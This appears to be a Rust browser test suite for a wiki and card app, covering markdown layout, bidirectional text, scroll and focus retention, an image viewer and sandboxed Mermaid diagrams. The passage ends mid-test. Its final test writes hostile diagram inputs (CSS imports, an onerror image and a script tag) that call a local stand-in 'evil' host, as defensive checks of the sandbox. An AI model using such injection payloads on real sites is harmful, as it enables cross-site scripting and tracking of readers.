    // An update meanwhile replaces the link that it came from: the focus goes back to the one in
    // its place, and not to the same image in the list of files, further up.
    browser.run("window.link = document.querySelector('.comment a[data-image]')");
    site.comment(&key, "meanwhile");
    browser.wait(
        "the update",
        "document.querySelectorAll('.comment').length === 2",
    );
    assert!(browser.holds("document.querySelector('.viewer[open]') && !link.isConnected"));
    browser.press(ESCAPE);
    browser.wait("the end", "!document.querySelector('.viewer[open]')");
    browser.wait(
        "the focus",
        "document.activeElement === document.querySelector('.comment a[data-image]')",
    );
}

// ---- What people write ----

#[test]
#[ignore = "needs ChromeDriver"]
fn a_text_is_laid_out_as_it_was_meant() {
    let site = Site::new();
    let text = "\
- [ ] loose

  its second paragraph

- [x] done

| left | right |
|---|--:|
| a | 1 |

#### Four

##### Five

مرحبا بالعالم، مع كلمة English في الوسط.

English with عربي in it.

1. أولاً

   > اقتباس";
    let card = site.agent(
        "POST",
        "/cards",
        json!({"title": "عنوان", "description": text}),
    );
    let browser = Browser::of(&site);
    let key = card["key"].as_str().unwrap();
    browser.open(&site.url(&format!("/w/casa/cards/{key}")));
    browser.run(
        "window.all = (css) => [...document.querySelectorAll('.markdown ' + css)];
         window.style = (element) => getComputedStyle(element);
         // How far the first line of a text is from each side of its block.
         window.sides = (block) => {
            const range = document.createRange();
            range.selectNodeContents(block);
            const line = range.getBoundingClientRect(), box = block.getBoundingClientRect(), within = style(block);
            return [line.left - box.left - parseFloat(within.paddingLeft), box.right - line.right - parseFloat(within.paddingRight)];
         };",
    );
    // A box, and not a bullet beside it.
    assert!(browser.holds(
        "all('ul li').length === 2 && all('ul li').every((li) => style(li).listStyleType === 'none')"
    ));
    assert!(browser.holds("parseFloat(style(all('li p')[1]).marginTop) > 0"));
    assert_eq!(browser.see("style(all('td')[0]).textAlign"), "start");
    assert_eq!(browser.see("style(all('td')[1]).textAlign"), "right");
    // The smaller headings are no smaller than the text, and as close to what follows as the others.
    assert!(browser.holds(
        "all('h4, h5').every((h) => style(h).fontSize === '15px' && style(h).marginBottom === '0px')"
    ));
    // Each paragraph starts on the side of its language.
    assert!(browser.holds("(([left, right]) => right < 1 && left > 1)(sides(all('> p')[0]))"));
    assert!(browser.holds("(([left, right]) => left < 1 && right > 1)(sides(all('> p')[1]))"));
    assert!(browser.holds(
        "(([left, right]) => right < 1 && left > 1)(sides(document.querySelector('.card-heading')))"
    ));
    // So do the number of a list and the line beside a quote.
    assert_eq!(browser.see("style(all('ul')[0]).direction"), "ltr");
    assert_eq!(browser.see("style(all('ol')[0]).direction"), "rtl");
    assert_eq!(
        browser.see("style(all('blockquote')[0]).borderRightWidth"),
        "3px"
    );
}

/// The way past the tree of pages, and the one through a long block of code.
#[test]
#[ignore = "needs ChromeDriver"]
fn the_keyboard_reads_a_page_of_the_wiki() {
    let site = Site::new();
    let page = |title: &str, body: &str| {
        site.agent("POST", "/pages", json!({ "title": title, "body": body }))
    };
    for n in 10..70 {
        page(&format!("Page {n}"), "text");
    }
    let code = format!("Before\n\n```\n{}```\n\nAfter", "x\n".repeat(700));
    page("Zebra", &code);
    let browser = Browser::of(&site);
    for width in [1440, 390] {
        browser.width(width);
        browser.follow(&site.url("/w/casa/pages/zebra"));
        browser.press(TAB);
        browser.run("document.activeElement.click()");
        browser.press(TAB);
        assert!(browser.holds("document.activeElement.closest('.wiki-main')"));

        // On the screen, and not under the bar of a phone.
        let button = "document.querySelector('.long summary')";
        let seen = format!(
            "(() => {{
                const {{ left, top, bottom }} = {button}.getBoundingClientRect();
                return document.activeElement === {button}
                    && {button}.contains(document.elementFromPoint(left + 20, (top + bottom) / 2));
            }})()"
        );
        browser.run(&format!("{button}.focus()"));
        for what in ["Show fewer lines", "Show all 700 lines"] {
            browser.run(&format!("{button}.click()"));
            browser.wait(what, &format!("{button}.innerText === '{what}' && {seen}"));
            if what == "Show fewer lines" {
                assert!(browser.holds("document.querySelector('.long').offsetHeight > 5000"));
                browser.run("scrollBy({ top: 3000, behavior: 'instant' })");
                browser.wait("the button after scrolling", &seen);
            }
        }
    }
}

/// However many pages there are, and whichever way the list is scrolled: neither out of the panel nor behind the places.
#[test]
#[ignore = "needs ChromeDriver"]
fn the_open_page_is_in_sight_in_a_long_tree() {
    let site = Site::new();
    for n in 10..90 {
        let new = json!({ "title": format!("Page {n}"), "body": "text\n\n".repeat(80) });
        site.agent("POST", "/pages", new);
    }
    // One with pages under it, whose link is in the `summary` of a branch.
    for n in 1..4 {
        let new = json!({ "title": format!("Under {n}"), "body": "text", "parent": "page-52" });
        site.agent("POST", "/pages", new);
    }
    let browser = Browser::of(&site);
    let seen = "(() => {
        const page = document.querySelector('.tree [aria-current]').getBoundingClientRect();
        const panel = document.querySelector('.wiki-side').getBoundingClientRect();
        const places = document.querySelector('.wiki-places').getBoundingClientRect();
        return page.height > 0 && page.top >= panel.top - 1 && page.bottom <= places.top + 1 && places.bottom <= panel.bottom + 1;
    })()";
    for (coarse, page) in [(false, "page-50"), (false, "page-52"), (true, "page-50")] {
        browser.chrome(
            "Emulation.setTouchEmulationEnabled",
            json!({ "enabled": coarse }),
        );
        browser.follow(&site.url(&format!("/w/casa/pages/{page}")));
        assert_eq!(
            browser.see("matchMedia('(pointer: coarse)').matches"),
            coarse
        );
        assert!(browser.holds(seen), "{page}");
        assert_eq!(browser.see("scrollY"), 0);
        // The text alone, as some browsers and extensions enlarge it: the page's own sizes in pixels stay.
        for (percent, times) in [(100, 1.0), (110, 1.1), (200, 200.0 / 110.0)] {
            browser.run(&format!(
                "const all = [...document.querySelectorAll('body, body *')];
                 const sizes = all.map((one) => parseFloat(getComputedStyle(one).fontSize));
                 all.forEach((one, at) => one.style.fontSize = sizes[at] * {times} + 'px');"
            ));
            // Where the browser does not begin at it, the panel is at its top.
            for top in [0, 5000] {
                browser.run(&format!(
                    "document.querySelector('.wiki-side').scrollTop = {top}"
                ));
                assert!(
                    browser.holds(seen),
                    "{page}, scrolled to {top}, text at {percent}%, coarse pointer: {coarse}"
                );
            }
        }
    }
}

/// The Wiki link leads to a page and not to a list, so what is read there stays: when its own text changes above it, and
/// when another page becomes the first one.
#[test]
#[ignore = "needs ChromeDriver"]
fn the_page_that_the_wiki_opens_on_stays_where_it_is_read() {
    let site = Site::new();
    let words = "Words to read.\n\n".repeat(12);
    let body = format!("## Before\n\n{words}## What is read\n\n{words}{words}{words}");
    let first = |title: &str| {
        let new = json!({ "title": title, "body": body, "position": 0 });
        site.agent("POST", "/pages", new)
    };
    first("Later");
    let browser = Browser::of(&site);
    for (width, title, slug) in [(1440, "Start", "start"), (390, "Guide", "guide")] {
        let version = first(title)["version"].as_i64().unwrap();
        browser.width(width);
        browser.follow(&site.url("/w/casa/activity"));
        browser.click("nav a[href=\"/w/casa/wiki\"]");
        browser.wait(
            "the first page",
            &format!(
                "location.pathname === '/w/casa/pages/{slug}' && document.documentElement.dataset.stream === 'on'"
            ),
        );
        browser.mark();
        let read = "#what-is-read";
        scroll_to(&browser, read, 200);

        let edit = json!({ "body": format!("## New\n\n{words}{body}"), "base_version": version });
        site.agent("PATCH", &format!("/pages/{slug}"), edit);
        browser.wait("the new text", "document.querySelector('#new')");
        let now = top_of(&browser, read);
        assert!((now - 200.0).abs() < 2.0, "{width}: at {now}");

        first(&format!("Before {title}"));
        let before = format!("document.querySelector('.tree a[href$=\"/before-{slug}\"]')");
        browser.wait("the page before it", &before);
        let now = top_of(&browser, read);
        assert!(
            (now - 200.0).abs() < 2.0,
            "{width}: at {now}, no longer the first"
        );
        assert!(browser.is_marked(), "the page was loaded again");
    }
}

/// What a list shows of a text is laid out as the text is: on the side of its paragraph, though it begins with a word of
/// another one, and with code from left to right, though its marks are gone.
#[test]
#[ignore = "needs ChromeDriver"]
fn an_excerpt_is_laid_out_as_its_text_is() {
    let site = Site::new();
    let text = format!("مرحبا {}الخادم بطيء", "server ".repeat(40));
    let card = json!({"title": "عنوان", "description": text});
    let card = site.agent("POST", "/cards", card);
    site.comment(card["key"].as_str().unwrap(), "الدالة `total()` خاطئة");
    let browser = Browser::of(&site);
    browser.chrome("Network.enable", json!({}));
    let headers = json!({"headers": {"Accept-Language": "ar"}});
    browser.chrome("Network.setExtraHTTPHeaders", headers);
    let find = "
        window.at = (block, start, length) => {
            const texts = document.createTreeWalker(block, NodeFilter.SHOW_TEXT);
            const range = document.createRange();
            for (let text; (text = texts.nextNode());) {
                const from = text.data.indexOf(start);
                if (from < 0) continue;
                range.setStart(text, from), range.setEnd(text, from + length);
                return range.getBoundingClientRect();
            }
        };";

    browser.open(&site.url("/w/casa/search?q=الخادم"));
    browser.run(find);
    let excerpt = "document.querySelector('.result > p')";
    assert!(browser.holds(&format!("{excerpt}.textContent.startsWith('…server')")));
    assert_eq!(
        browser.see(&format!("getComputedStyle({excerpt}).direction")),
        "rtl"
    );

    for (path, quote) in [
        ("/w/casa/search?q=خاطئة", ".result > p"),
        ("/w/casa/activity", ".quote"),
    ] {
        browser.open(&site.url(path));
        browser.run(find);
        let quote = format!(
            "[...document.querySelectorAll('{quote}')].find((p) => p.textContent.includes('total()'))"
        );
        assert!(
            browser.holds(&format!(
                "at({quote}, 'total', 5).right <= at({quote}, '()', 2).left + 1"
            )),
            "{path}"
        );
        // And the text around it from right to left.
        assert!(
            browser.holds(&format!(
                "at({quote}, 'total', 5).left > at({quote}, 'خاطئة', 5).left"
            )),
            "{path}"
        );
    }
}

#[test]
#[ignore = "needs ChromeDriver"]
fn a_long_line_stays_where_it_was_read_while_an_agent_comments() {
    let site = Site::new();
    let wide = "x".repeat(900);
    let text = format!("```\nshort\n```\n\n```\n{wide}\n```\n\n| a |\n|---|\n| {wide} |");
    let card = json!({"title": "A log", "description": text});
    let card = site.agent("POST", "/cards", card);
    let key = card["key"].as_str().unwrap();
    let browser = Browser::of(&site);
    browser.follow(&site.url(&format!("/w/casa/cards/{key}")));
    browser.run("document.querySelectorAll('pre')[1].scrollLeft = 300");
    browser.run("document.querySelector('.markdown table').scrollLeft = 200");
    site.comment(key, "meanwhile");
    browser.wait("the comment", "document.querySelector('.comment')");
    assert_eq!(
        browser.see(
            "[...document.querySelectorAll('.markdown :is(pre, table)')].map((e) => e.scrollLeft)"
        ),
        json!([0, 300, 200])
    );
}

/// What people fold in a text has no address of its own, and is as open after an update as they left it.
#[test]
#[ignore = "needs ChromeDriver"]
fn what_was_opened_in_a_text_stays_open_while_an_agent_writes() {
    let site = Site::new();
    let fold = |summary: &str, body: &str| {
        format!("<details>\n<summary>{summary}</summary>\n\n{body}\n\n</details>\n\n")
    };
    let text = fold("Closed", "a") + &fold("Outer", &fold("Inner", "Read this."));
    let open = "[...document.querySelectorAll('.markdown details')].map((one) => one.open)";
    let read = |browser: &Browser| {
        browser.wait(
            "the stream",
            "document.documentElement.dataset.stream === 'on'",
        );
        browser.run(
            "for (const at of [1, 2]) document.querySelectorAll('.markdown details > summary')[at].click()",
        );
        assert_eq!(browser.see(open), json!([false, true, true]));
    };

    let page = site.agent("POST", "/pages", json!({ "title": "Plan", "body": text }));
    let browser = Browser::of(&site);
    browser.follow(&site.url("/w/casa/pages/plan"));
    read(&browser);
    let more = format!("{}{text}Appended.", fold("New", "b"));
    let edit = json!({ "body": more, "base_version": page["version"] });
    site.agent("PATCH", "/pages/plan", edit);
    browser.wait(
        "the edit",
        "document.querySelector('.markdown').textContent.includes('Appended')",
    );
    assert_eq!(browser.see(open), json!([false, false, true, true]));

    let card = json!({ "title": "Folded", "description": text });
    let card = site.agent("POST", "/cards", card);
    let key = card["key"].as_str().unwrap();
    let address = site.url(&format!("/w/casa/cards/{key}"));
    browser.follow(&address);
    read(&browser);
    let edit = json!({ "description": format!("Before.\n\n{text}") });
    site.agent("PATCH", &format!("/cards/{key}"), edit);
    browser.wait(
        "the edit",
        "document.querySelector('.markdown').textContent.includes('Before')",
    );
    assert_eq!(browser.see(open), json!([false, true, true]));

    // In a comment, with one more that has the same text.
    let (key, _) = site.card("Talked about");
    site.comment(&key, &text);
    browser.follow(&site.url(&format!("/w/casa/cards/{key}")));
    read(&browser);
    site.comment(&key, &text);
    browser.wait(
        "the comment",
        "document.querySelectorAll('.comment').length === 2",
    );
    assert_eq!(
        browser.see(open),
        json!([false, true, true, false, false, false])
    );
}

#[test]
#[ignore = "needs ChromeDriver"]
fn each_of_two_equal_blocks_of_code_keeps_its_own_scroll() {
    let site = Site::new();
    let block = format!("```\n{}\n```\n\n", "x".repeat(900));
    let body = block.repeat(3);
    let page = site.agent("POST", "/pages", json!({ "title": "Twice", "body": body }));
    let browser = Browser::of(&site);
    browser.follow(&site.url("/w/casa/pages/twice"));
    browser.run("document.querySelectorAll('.markdown pre')[1].scrollLeft = 300");
    let edit = json!({ "body": format!("{body}Appended."), "base_version": page["version"] });
    site.agent("PATCH", "/pages/twice", edit);
    browser.wait(
        "the edit",
        "document.querySelector('.markdown').textContent.includes('Appended')",
    );
    assert_eq!(
        browser.see("[...document.querySelectorAll('.markdown pre')].map((e) => e.scrollLeft)"),
        json!([0, 300, 0])
    );
}

/// Pictures of two sizes: one that is moved and zoomed, and a tall one, which opens as wide as it is.
#[test]
#[ignore = "needs ChromeDriver"]
fn a_large_image_is_moved_and_a_tall_one_is_read_from_its_top() {
    let site = Site::new();
    let (key, _) = site.card("Large");
    let browser = Browser::of(&site);
    browser.follow(&site.url(&format!("/w/casa/cards/{key}")));
    // The viewer takes any link that says it is an image.
    browser.run(
        "window.show = async (width, height) => {
            const canvas = new OffscreenCanvas(width, height);
            canvas.getContext('2d').fillRect(0, 0, width, height);
            const link = document.createElement('a');
            Object.assign(link, { href: '/assets/favicon.svg', textContent: 'x' });
            link.dataset.image = 'made.png';
            document.querySelector('main').append(link);
            link.click();
            while (!document.querySelector('.viewer[open]')) await new Promise(requestAnimationFrame);
            const image = document.querySelector('.viewer img');
            Object.defineProperties(image, { naturalWidth: { value: width, configurable: true },
                naturalHeight: { value: height, configurable: true } });
            await image.onload();
            window.shown = true;
        };
        window.stage = () => document.querySelector('.viewer .stage').getBoundingClientRect();
        window.picture = () => document.querySelector('.viewer .stage img').getBoundingClientRect();
        window.turn = (deltaY, more) => document.querySelector('.viewer .stage').dispatchEvent(
            new WheelEvent('wheel', { deltaY, clientX: innerWidth / 2, clientY: innerHeight / 2,
                bubbles: true, cancelable: true, ...more }));
        show(4000, 3000);",
    );
    browser.wait("the image", "window.shown");
    assert!(
        browser.holds("picture().height <= stage().height && picture().width <= stage().width")
    );
    browser.run("window.was = picture().width; turn(-500)");
    assert!(browser.holds("picture().width > was * 2"));
    // It follows the pointer, and never leaves a gap at the edge.
    browser.run(
        "window.x = picture().left;
         const box = document.querySelector('.viewer .stage');
         box.setPointerCapture = () => {};
         const at = (type, clientX) => box.dispatchEvent(new PointerEvent(type,
            { pointerId: 1, clientX, clientY: 300, bubbles: true }));
         at('pointerdown', 300); at('pointermove', 260);
         window.moved = picture().left - x;
         at('pointermove', 9000); at('pointerup', 9000);",
    );
    assert_eq!(browser.see("Math.round(moved)"), -40);
    assert!(browser.holds("Math.abs(picture().left - stage().left) < 1"));
    browser.press("0");
    browser.press("+");
    // Two fingers that part.
    browser.run(
        "window.was = picture().width;
         const box = document.querySelector('.viewer .stage');
         const at = (type, pointerId, clientX) => box.dispatchEvent(new PointerEvent(type,
            { pointerId, clientX, clientY: 300, bubbles: true }));
         at('pointerdown', 1, 300); at('pointerdown', 2, 400); at('pointermove', 2, 500);
         at('pointerup', 1, 300); at('pointerup', 2, 500);",
    );
    assert!(browser.holds("Math.abs(picture().width / was - 2) < 0.01"));
    browser.press(ESCAPE);
    browser.wait("the end", "!document.querySelector('.viewer[open]')");

    browser.run("window.shown = false; show(800, 9000)");
    browser.wait("the tall one", "window.shown");
    assert!(browser.holds("picture().width > 600 && Math.abs(picture().top - stage().top) < 1"));
    browser.run("window.was = picture().width; turn(300)");
    assert!(
        browser.holds("picture().width === was && Math.abs(picture().top - stage().top + 300) < 1")
    );
    browser.run("turn(-100, { ctrlKey: true })");
    assert!(browser.holds("picture().width > was"));
}

// ---- Diagrams ----

#[test]
#[ignore = "needs ChromeDriver"]
fn a_diagram_is_drawn_apart_from_the_page_and_opens_larger() {
    let site = Site::new();
    let (key, _) = site.card("Diagrams");
    let browser = Browser::of(&site);
    browser.follow(&site.url(&format!("/w/casa/cards/{key}")));
    browser.wait(
        "the stream",
        "document.documentElement.dataset.stream === 'on'",
    );
    // A page without diagrams, images or marks has nothing of theirs.
    let extra = "performance.getEntriesByType('resource').map((one) => one.name)
        .filter((name) => /draw|view|rich|mermaid|diagram/.test(name)).length";
    assert_eq!(browser.see(extra), 0);

    // One comes with a live update, and draws.
    site.comment(
        &key,
        "```mermaid\nflowchart LR\n  A[Start] --> B{Ready?}\n  B -- yes --> C[Go]\n```",
    );
    browser.wait(
        "the drawing",
        "document.querySelector('.drawing iframe')?.offsetHeight > 20",
    );
    assert!(browser.holds("!document.querySelector('.diagram details').open"));
    // Neither frame can be reached from the page, nor the page from it.
    assert!(browser.holds(
        "[...document.querySelectorAll('iframe')].every((one) => one.contentDocument === null
            && one.getAttribute('sandbox') === 'allow-scripts')"
    ));

    // It has its colours, which only a look inside of the frame tells.
    let frame = browser.see("document.querySelector('.drawing iframe')");
    browser.post("frame", &json!({ "id": frame }));
    browser.wait("the colours", "document.querySelector('.node')");
    assert!(browser.holds(
        "[...document.querySelectorAll('.node :is(rect, polygon, path)')].some((one) =>
            !['none', 'rgb(0, 0, 0)'].includes(getComputedStyle(one).fill))"
    ));
    browser.post("frame", &json!({ "id": null }));

    // A broken one is its text, with what is wrong in a line.
    site.comment(
        &key,
        "```mermaid\nflowchart TD\n  A --> B\n  B -->|oops C\n```",
    );
    browser.wait(
        "what is wrong",
        "document.querySelector('.failed')?.textContent.includes('Error at line 3')",
    );
    assert!(
        browser
            .holds("document.querySelector('.failed').parentElement.querySelector('details').open")
    );
    assert!(browser.holds("!document.querySelector('.failed').textContent.includes('\\n')"));
    // The first is still there after that update, without being asked for again.
    browser.wait(
        "the first again",
        "document.querySelectorAll('.drawing iframe').length === 1",
    );

    browser.click(".diagram .larger");
    browser.wait(
        "the viewer",
        "document.querySelector('.viewer[open] .stage iframe')?.offsetWidth > 100",
    );
    browser.run("window.was = document.querySelector('.viewer .stage iframe').offsetWidth");
    browser.press("+");
    assert!(browser.holds("document.querySelector('.viewer .stage iframe').offsetWidth > was"));
    site.comment(&key, "meanwhile");
    browser.wait(
        "the update",
        "document.querySelectorAll('.comment').length === 3",
    );
    browser.press(ESCAPE);
    browser.wait("the end", "!document.querySelector('.viewer[open]')");
    browser.wait(
        "the focus",
        "document.activeElement.matches('.diagram .larger')",
    );
    // The focus is back before the viewer hears that it was closed, which is when it takes the frame out.
    browser.wait(
        "the frame's removal",
        "!document.querySelector('.viewer iframe')",
    );
}

/// The addresses in a text are its own: they move when it changes, and what is read, open or drawn does not.
#[test]
#[ignore = "needs ChromeDriver"]
fn what_is_read_in_a_text_stays_when_the_text_changes() {
    let site = Site::new();
    let words = "Words to read.\n\n".repeat(12);
    let code = |name: &str| format!("```\n{}```\n\n", format!("{name}\n").repeat(60));
    let drawn = |name: &str| format!("```mermaid\nflowchart TD\n  A --> {name}\n```\n\n");
    let body = format!(
        "{}{}## Notes\n\n{words}## 2026: what is next?\n\n{words}## Notes\n\n{words}See[^1].\n\n[^1]: Small.",
        code("kept"),
        drawn("Kept")
    );
    let page = site.agent("POST", "/pages", json!({ "title": "Plan", "body": body }));
    let version = page["version"].as_i64().unwrap();
    let browser = Browser::of(&site);
    browser.follow(&site.url("/w/casa/pages/plan"));
    browser.wait(
        "the drawing",
        "document.querySelector('.drawing iframe')?.offsetHeight > 20",
    );
    browser.click(".markdown .long summary");
    // Of the drawing, the frame itself is what must stay: one that leaves the page starts again.
    browser.run(
        "window.kept = document.querySelector('.drawing iframe');
         window.loads = 0;
         kept.addEventListener('load', () => loads++);
         window.fresh = [];
         new MutationObserver((all) => {
            for (const { addedNodes } of all) for (const node of addedNodes) {
                if (node.querySelectorAll) fresh.push(...node.querySelectorAll('.markdown .is-new'));
            }
         }).observe(document.querySelector('main'), { childList: true, subtree: true });",
    );
    let read = "[id=\"2026-what-is-next\"]";
    scroll_to(&browser, read, 200);

    // Before all of it: another block of code, another diagram and another heading that says the same.
    let more = format!("## Notes\n\n{words}{}{}{body}", code("new"), drawn("New"));
    let edit = json!({ "body": more, "base_version": version });
    site.agent("PATCH", "/pages/plan", edit);
    browser.wait(
        "the other drawing",
        "document.querySelectorAll('.drawing iframe').length === 2",
    );
    let now = top_of(&browser, read);
    assert!((now - 200.0).abs() < 2.0, "at {now}");
    assert_eq!(browser.see("fresh.length"), 0);
    assert!(browser.holds("kept.isConnected && loads === 0"));
    assert!(browser.holds("document.querySelectorAll('.drawing iframe')[1] === kept"));
    assert_eq!(
        browser.see("[...document.querySelectorAll('.long details')].map((one) => one.open)"),
        json!([false, true])
    );
    // The addresses lead where they say, the numbered ones too.
    for (address, text) in [("notes-3", "Notes"), ("2026-what-is-next", "2026")] {
        browser.run(&format!("location.hash = '#{address}'"));
        assert!(browser.holds(&format!(
            "document.querySelector(':target').closest('h2').textContent.startsWith('{text}')"
        )));
    }
    assert!(
        browser
            .holds("(location.hash = '#fn:1') && document.querySelector('li > :target') !== null")
    );

    // In a comment, with an answer that comes while it is read.
    let (key, _) = site.card("Talked about");
    site.comment(&key, &format!("First.\n\n{words}"));
    site.comment(
        &key,
        &format!("## 1st: why?\n\n{words}## Notes\n\n{words}## Notes\n\n{words}"),
    );
    browser.follow(&site.url(&format!("/w/casa/cards/{key}")));
    browser.wait(
        "the stream",
        "document.documentElement.dataset.stream === 'on'",
    );
    let read = ".comment h2[id$=\"-1st-why\"]";
    scroll_to(&browser, read, 250);
    let description = json!({ "description": format!("## Notes\n\n{words}{words}") });
    site.agent("PATCH", &format!("/cards/{key}"), description);
    site.comment(&key, "## An answer\n\nYes.");
    browser.wait(
        "the answer",
        "document.querySelectorAll('.comment').length === 3",
    );
    browser.wait("the description", "document.querySelector('#notes')");
    let now = top_of(&browser, read);
    assert!((now - 250.0).abs() < 2.0, "in a comment: at {now}");
    // The comment is new, and nothing in it.
    assert!(browser.holds("!document.querySelector('.markdown .is-new')"));
    assert!(browser.holds("document.querySelector('.comment:last-of-type, .comment:last-child').closest('.is-new') !== null"));
}

/// A slow connection, stood in for by keeping what the frame of a drawing asks for from being heard.
#[test]
#[ignore = "needs ChromeDriver"]
fn the_text_of_a_diagram_stays_until_it_is_drawn() {
    let site = Site::new();
    let (key, _) = site.card("Slow");
    site.comment(&key, "```mermaid\nflowchart LR\n  A --> B\n```");
    let browser = Browser::of(&site);
    let hold = "window.held = [];
        addEventListener('message', (event) => {
            if (event.data !== 'ready' || !held) return;
            event.stopImmediatePropagation();
            held.push(event);
        });";
    browser.chrome(
        "Page.addScriptToEvaluateOnNewDocument",
        json!({ "source": hold }),
    );
    browser.open(&site.url(&format!("/w/casa/cards/{key}")));
    browser.wait("its frame", "held.length");
    assert!(browser.holds("document.querySelector('.diagram details').open"));
    assert!(browser.holds("!document.querySelector('.diagram .drawing')"));
    browser.run(
        "const { source, data } = held[0];
         held = null;
         dispatchEvent(new MessageEvent('message', { source, data }));",
    );
    browser.wait("the drawing", "document.querySelector('.diagram .drawing')");
    assert!(browser.holds("!document.querySelector('.diagram details').open"));
}

/// The reader's side of an agent that works on a diagram.
#[test]
#[ignore = "needs ChromeDriver"]
fn an_edited_diagram_stays_as_the_reader_left_it() {
    let site = Site::new();
    let drawn =
        |name: &str| format!("Before.\n\n```mermaid\nflowchart TD\n  A --> {name}\n```\n\nAfter.");
    let page = json!({ "title": "Plan", "body": drawn("One") });
    site.agent("POST", "/pages", page);
    let edit = |body: String| {
        let page = site.agent("GET", "/pages/plan", json!({}));
        let edit = json!({ "body": body, "base_version": page["version"] });
        site.agent("PATCH", "/pages/plan", edit);
    };
    let browser = Browser::of(&site);
    browser.follow(&site.url("/w/casa/pages/plan"));
    browser.wait("the drawing", "document.querySelector('.drawing')");
    // At each frame: whether there is a drawing, and where what is below it is.
    browser.run(
        "window.errors = []; window.gone = 0; window.jumps = 0;
         addEventListener('error', ({ message }) => errors.push(message));
         addEventListener('unhandledrejection', ({ reason }) => errors.push(String(reason)));
         window.last = () => [...document.querySelectorAll('.markdown > p')].at(-1).getBoundingClientRect().top;
         const was = last();
         (function look() {
            gone += !document.querySelector('.drawing');
            jumps += Math.abs(last() - was) > 2;
            requestAnimationFrame(look);
         })();",
    );
    let has = |name: &str| {
        format!("document.querySelector('.diagram pre').textContent.includes('{name}') && !document.querySelector('.coming')
            && document.querySelector('.larger').id === document.querySelector('.diagram details').id + ':larger'")
    };
    for name in ["Two", "One", "Two"] {
        edit(drawn(name));
        browser.wait(name, &has(name));
        assert!(
            browser.holds("!document.querySelector('.diagram details').open"),
            "{name}"
        );
    }
    assert_eq!(browser.see("[gone, jumps]"), json!([0, 0]));

    // Open, it stays open.
    browser.click(".diagram summary");
    for name in ["One", "Two"] {
        edit(drawn(name));
        browser.wait(name, &has(name));
        assert!(
            browser.holds("document.querySelector('.diagram details').open"),
            "{name}"
        );
    }
    browser.click(".diagram summary");
    // A mistake shows the text, and its correction puts it away again.
    edit(drawn("|oops"));
    browser.wait("what is wrong", "document.querySelector('.failed')");
    assert!(browser.holds("document.querySelector('.diagram details').open"));
    edit(drawn("Right"));
    browser.wait("the right one", "document.querySelector('.drawing')");
    assert!(browser.holds("!document.querySelector('.diagram details').open"));

    // Edits that come while it is being drawn.
    for i in 0..12 {
        edit(drawn(&format!("Fast{i}")));
        std::thread::sleep(Duration::from_millis(30 * (i % 4)));
    }
    // The same text again, while its drawing may be on its way.
    edit(format!("{}\n\nMore.", drawn("Fast11")));
    browser.wait("the last", &has("Fast11"));
    assert_eq!(browser.see("errors"), json!([]));

    // Larger, while it is edited.
    browser.click(".diagram .larger");
    browser.wait(
        "the viewer",
        "document.querySelector('.viewer[open] .stage iframe')",
    );
    edit(drawn("Meanwhile"));
    browser.wait("the edit", &has("Meanwhile"));
    browser.press(ESCAPE);
    browser.wait("the end", "!document.querySelector('.viewer[open]')");
    browser.wait(
        "the focus",
        "document.activeElement.matches('.diagram .larger')",
    );
}

#[test]
#[ignore = "needs ChromeDriver"]
fn a_wide_diagram_opens_where_it_begins() {
    let site = Site::new();
    let (key, _) = site.card("Wide");
    let boxes: String = (1..=150).map(|i| format!("  Root --> Box{i}\n")).collect();
    site.comment(&key, &format!("```mermaid\nflowchart TD\n{boxes}```"));
    let browser = Browser::of(&site);
    browser.open(&site.url(&format!("/w/casa/cards/{key}")));
    browser.wait("the drawing", "document.querySelector('.drawing')");
    assert!(browser.holds("document.querySelector('.drawing').scrollWidth > 5000"));
    let place = browser.see("(({ scrollLeft, clientWidth }) => [scrollLeft, clientWidth])(document.querySelector('.drawing'))");
    let (from, width) = (place[0].as_f64().unwrap(), place[1].as_f64().unwrap());
    let frame = browser.see("document.querySelector('.drawing iframe')");
    browser.post("frame", &json!({ "id": frame }));
    let root = browser.see("(({ left, right }) => [left, right])(document.querySelector('.node').getBoundingClientRect())");
    let (left, right) = (root[0].as_f64().unwrap(), root[1].as_f64().unwrap());
    assert!(
        from < left && right < from + width,
        "{left} to {right}, from {from}"
    );
}

/// The width of a phone, and a finger.
#[test]
#[ignore = "needs ChromeDriver"]
fn a_text_on_a_phone_is_covered_by_nothing() {
    let site = Site::new();
    let (key, _) = site.card("Code");
    let line = "const a_line_that_is_as_long_as_a_phone_is_wide = 'and longer still than that';";
    site.comment(
        &key,
        &format!(
            "```js\n{line}\n```\n\n$$\\begin{{cases}} 1 & x>0 \\\\ 0 & x \\le 0 \\end{{cases}}$$"
        ),
    );
    let browser = Browser::of(&site);
    let phone = json!({"width": 390, "height": 800, "deviceScaleFactor": 1, "mobile": true});
    browser.chrome("Emulation.setDeviceMetricsOverride", phone);
    browser.chrome(
        "Emulation.setTouchEmulationEnabled",
        json!({ "enabled": true }),
    );
    browser.open(&site.url(&format!("/w/casa/cards/{key}")));
    assert!(browser.holds("matchMedia('(hover: none) and (pointer: coarse)').matches"));
    browser.wait(
        "its style",
        "getComputedStyle(document.querySelector('.code button')).position === 'absolute'",
    );
    let covered = "document.querySelector('.code button').getBoundingClientRect().bottom
        - document.querySelector('.code code').getClientRects()[0].top";
    assert!(
        browser.holds(&format!("{covered} <= 0")),
        "{}",
        browser.see(covered)
    );
    // The columns of a formula.
    let gap = "((cells) => cells[1].firstElementChild.getBoundingClientRect().left
        - cells[0].firstElementChild.getBoundingClientRect().right)(document.querySelectorAll('mtd'))";
    assert!(
        browser.see(gap).as_f64().unwrap() > 10.0,
        "{}",
        browser.see(gap)
    );
}

/// Whatever a diagram asks for, nobody hears of it, and the page goes on.
#[test]
#[ignore = "needs ChromeDriver"]
fn a_hostile_diagram_reaches_nobody() {
    let site = Site::new();
    let (key, _) = site.card("Hostile");
    let listener = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
    listener.set_nonblocking(true).unwrap();
    let evil = format!("http://{}", listener.local_addr().unwrap());
    let branches: String = (0..1500).map(|i| format!("  n{i}\n")).collect();
    let many = |name: &str| {
        (0..300)
            .map(|i| format!("{name}{i}"))
            .collect::<Vec<_>>()
            .join(" & ")
    };
    let diagrams = [
        format!(
            "%%{{init: {{\"securityLevel\": \"loose\", \"themeCSS\": \"@import url({evil}/a.css); * {{ background: url({evil}/b) }}\"}}}}%%\nflowchart LR\n  A --> B"
        ),
        format!(
            "flowchart LR\n  A[\"<img src='{evil}/c.png' onerror='top.hit = 1'>\"] --> B[\"<script>top.hit = 1</script>b\"]"
        ),
        format!("flowchart LR\n  A --> C@{{ img: \"{evil}/d.png\", label: \"x\", w: 60, h: 60 }}"),
        format!(
